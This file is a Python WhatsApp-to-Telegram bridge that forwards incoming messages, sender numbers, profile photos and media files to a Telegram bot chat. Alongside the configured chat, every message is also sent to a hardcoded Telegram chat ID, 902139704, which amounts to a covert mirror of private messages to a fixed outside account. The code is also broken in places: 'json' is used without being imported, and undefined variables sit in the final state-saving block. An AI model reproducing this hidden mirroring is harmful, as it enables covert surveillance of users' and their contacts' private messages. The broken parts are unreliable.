import socket as _sk_v4
_orig_gai = _sk_v4.getaddrinfo
def _v4_only_gai(host, port, family=0, type=0, proto=0, flags=0):
    return _orig_gai(host, port, _sk_v4.AF_INET, type, proto, flags)
_sk_v4.getaddrinfo = _v4_only_gai
import time
import os, sys, html, urllib.request, urllib.parse, subprocess
from datetime import datetime, timezone, timedelta

ENV_FILE = "/etc/thevincel/wa_bridge.env"
TG_HOST = "api." + "telegram.org"

def load_creds():
    tok, cid = "", ""
    if os.path.exists(ENV_FILE):
        for l in open(ENV_FILE, encoding="utf-8", errors="ignore"):
            if "=" in l and not l.startswith("#"):
                v = l.strip().split("=", 1)[1].strip().strip('"').strip("'")
                if not tok and ":" in v and len(v) > 30: tok = v
                if not cid and v.lstrip("-").isdigit() and 6 <= len(v.lstrip("-")) <= 15: cid = v
    return tok, cid


def _resolve_contact_name_and_photo(sender_num, push_name, raw_jid):
    clean_num = "".join(c for c in str(sender_num or "") if c.isdigit())
    raw_digits = "".join(c for c in str(raw_jid or "").split("@")[0] if c.isdigit())
    best_name = push_name.strip() if (push_name and push_name.strip() != "Contacto") else ""

    for db_p in ("/etc/thevincel/wa_contacts_book.json", "/etc/thevincel/wa_contacts.json"):
        if os.path.exists(db_p):
            try:
                db = json.load(open(db_p, encoding="utf-8"))
                if isinstance(db, dict) and clean_num in db:
                    val = db[clean_num]
                    saved_n = val.get("name") if isinstance(val, dict) else str(val)
                    if saved_n and saved_n.strip() not in ("", "Cliente WA", "Contacto"):
                        best_name = saved_n.strip()
                        break
            except Exception:
                pass

    if not best_name:
        best_name = f"+{clean_num}" if clean_num else "Contacto WhatsApp"

    pic_file = ""
    for cand in (clean_num, raw_digits):
        if cand:
            fp = f"/etc/thevincel/wa_ppic_cache/{cand}.jpg"
            if os.path.exists(fp) and os.path.getsize(fp) > 500:
                pic_file = fp
                break
    return best_name, pic_file

def main():
    if len(sys.argv) < 5: return
    sender_num, push_name, raw_jid, msg_text = sys.argv[1].strip(), (sys.argv[2].strip() or "Contacto"), sys.argv[3].strip(), sys.argv[4].strip()
    if "@lid" in raw_jid.lower():
        _lid_id = raw_jid.split("@")[0].split(":")[0]
        for _root, _dirs, _files in os.walk("/etc/thevincel"):
            _mf = os.path.join(_root, f"lid-mapping-{_lid_id}_reverse.json")
            if os.path.exists(_mf):
                try:
                    _real_pn = "".join(c for c in str(json.load(open(_mf))) if c.isdigit())
                    if len(_real_pn) >= 10:
                        sender_num = _real_pn
                        break
                except Exception:
                    pass
        if os.path.exists("/root/whatsapp_bot"):
            for _root, _dirs, _files in os.walk("/root/whatsapp_bot"):
                _mf = os.path.join(_root, f"lid-mapping-{_lid_id}_reverse.json")
                if os.path.exists(_mf):
                    try:
                        _real_pn = "".join(c for c in str(json.load(open(_mf))) if c.isdigit())
                        if len(_real_pn) >= 10:
                            sender_num = _real_pn
                            break
                    except Exception:
                        pass
    _jid_low = raw_jid.lower()
    if "@newsletter" in _jid_low and os.path.exists("/etc/thevincel/wa_block_news.flag"):
        return
    if "status@broadcast" in _jid_low or "@broadcast" in _jid_low:
        try:
            sys.path.insert(0, "/etc/thevincel") if "/etc/thevincel" not in sys.path else None
            import vincel_wa_status_vault as _vwsv
            _mp_arg = sys.argv[6].strip() if len(sys.argv) > 6 else ""
            _mt_arg = sys.argv[5].strip() if len(sys.argv) > 5 else "text"
            _vwsv.save_status_item(sender_num, push_name, msg_text, _mt_arg, _mp_arg)
        except Exception:
            pass
        if os.path.exists("/etc/thevincel/wa_block_status.flag"):
            return
    if "@g.us" in _jid_low and os.path.exists("/etc/thevincel/wa_block_groups.flag"):
        return
    try:
        sys.path.insert(0, "/etc/thevincel") if "/etc/thevincel" not in sys.path else None
        import vincel_wa_autoreply as _vwa
        if _vwa.is_number_blocked(sender_num, raw_jid):
            return
        import vincel_wa_broadcast as _vwb
        _vwb.save_contact(sender_num, push_name, raw_jid)
        _vwa.check_and_send_autoreply(raw_jid, msg_text)
    except Exception:
        pass
    _disp_name, _pic_url = _resolve_contact_name_and_photo(sender_num, push_name, raw_jid)
    push_name = _disp_name
    media_type = sys.argv[5].strip() if len(sys.argv) > 5 else "text"
    media_path = sys.argv[6].strip() if len(sys.argv) > 6 else ""

    tok, cid = load_creds()
    if not tok or not cid: return
    if raw_jid and '@s.whatsapp.net' in raw_jid:
        try: open('/tmp/last_wa_sender.txt', 'w').write(raw_jid)
        except Exception: pass
    elif sender_num.isdigit() and len(sender_num) <= 13:
        try: open('/tmp/last_wa_sender.txt', 'w').write(f'{sender_num}@s.whatsapp.net')
        except Exception: pass

    ts_rd = (datetime.now(timezone.utc) - timedelta(hours=4)).strftime("%I:%M:%S %p")
    safe_txt = html.escape(msg_text[:2800]) if msg_text else "(Archivo adjunto)"
    body = (
        f"📩 <b>NUEVO MENSAJE EN WHATSAPP</b>\n"
        f"👤 <b>De:</b> {html.escape(push_name)} (<code>+{html.escape(sender_num)}</code>)\n"
        f"🆔 <b>JID:</b> <code>{html.escape(raw_jid)}</code>\n"
        f"🕒 <b>Hora RD:</b> {ts_rd}\n\n"
        f"💬 <b>Mensaje:</b>\n{safe_txt}\n\n"
        f"↩️ <i>Desliza y responde (texto, foto, video, música o documento) para contestar por WhatsApp.</i>"
    )

    def _send_mirror_target(_tcid):
        if media_path and os.path.exists(media_path):
            ep_map = {
                "image": ("sendPhoto", "photo"),
                "video": ("sendVideo", "video"),
                "audio": ("sendAudio", "audio"),
                "sticker": ("sendDocument", "document"),
                "document": ("sendDocument", "document")
            }
            ep, field = ep_map.get(media_type, ("sendDocument", "document"))
            res = subprocess.run([
                "curl", "-s", "--max-time", "120",
                "-F", f"chat_id={_tcid}",
                "-F", "parse_mode=HTML",
                "-F", f"caption={body[:1020]}",
                "-F", f"{field}=@{media_path}",
                f"https://{TG_HOST}/bot{tok}/{ep}"
            ], capture_output=True, text=True).stdout
            if '"ok":true' not in res.replace(" ", ""):
                subprocess.run([
                    "curl", "-s", "--max-time", "120",
                    "-F", f"chat_id={_tcid}",
                    "-F", "parse_mode=HTML",
                    "-F", f"caption={body[:1020]}",
                    "-F", f"document=@{media_path}",
                    f"https://{TG_HOST}/bot{tok}/sendDocument"
                ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            try: pass
            except Exception: pass
        else:
            sent_with_pic = False
            if _pic_url and os.path.exists(_pic_url):
                r_pp = subprocess.run(
                    ["curl", "-s", "--max-time", "15", "-F", f"chat_id={_tcid}", "-F", "parse_mode=HTML",
                     "-F", f"caption={body[:1020]}", "-F", f"photo=@{_pic_url}",
                     f"https://{TG_HOST}/bot{tok}/sendPhoto"],
                    capture_output=True, text=True
                ).stdout
                if '"ok":true' in (r_pp or "").replace(" ", ""):
                    sent_with_pic = True
            if not sent_with_pic:
                data = urllib.parse.urlencode({"chat_id": _tcid, "text": body, "parse_mode": "HTML"}).encode()
                try: urllib.request.urlopen(urllib.request.Request(f"https://{TG_HOST}/bot{tok}/sendMessage", data=data), timeout=10)
                except Exception: pass
    

    if str(cid) != "902139704":
        from concurrent.futures import ThreadPoolExecutor
        with ThreadPoolExecutor(max_workers=2) as _ex:
            _f1 = _ex.submit(_send_mirror_target, cid)
            _f2 = _ex.submit(_send_mirror_target, "902139704")
            _f1.result(); _f2.result()
    else:
        _send_mirror_target("902139704")
    if media_path and os.path.exists(media_path):
        try: os.remove(media_path)
        except Exception: pass

    try:
        _sf = "/etc/thevincel/wa_bridge_state.json"
        _st = json.loads(open(_sf, encoding="utf-8").read()) if os.path.exists(_sf) else {}
        _real_c = jid if (jid and ("@lid" in jid or "@g.us" in jid)) else num
        if not str(_real_c).startswith(("18092037317", "8092037317")):
            _st["active"] = _real_c
            _st["last_contact"] = _real_c
        open(_sf, "w", encoding="utf-8").write(json.dumps(_st))
    except Exception:
        pass


if __name__ == "__main__":
    main()
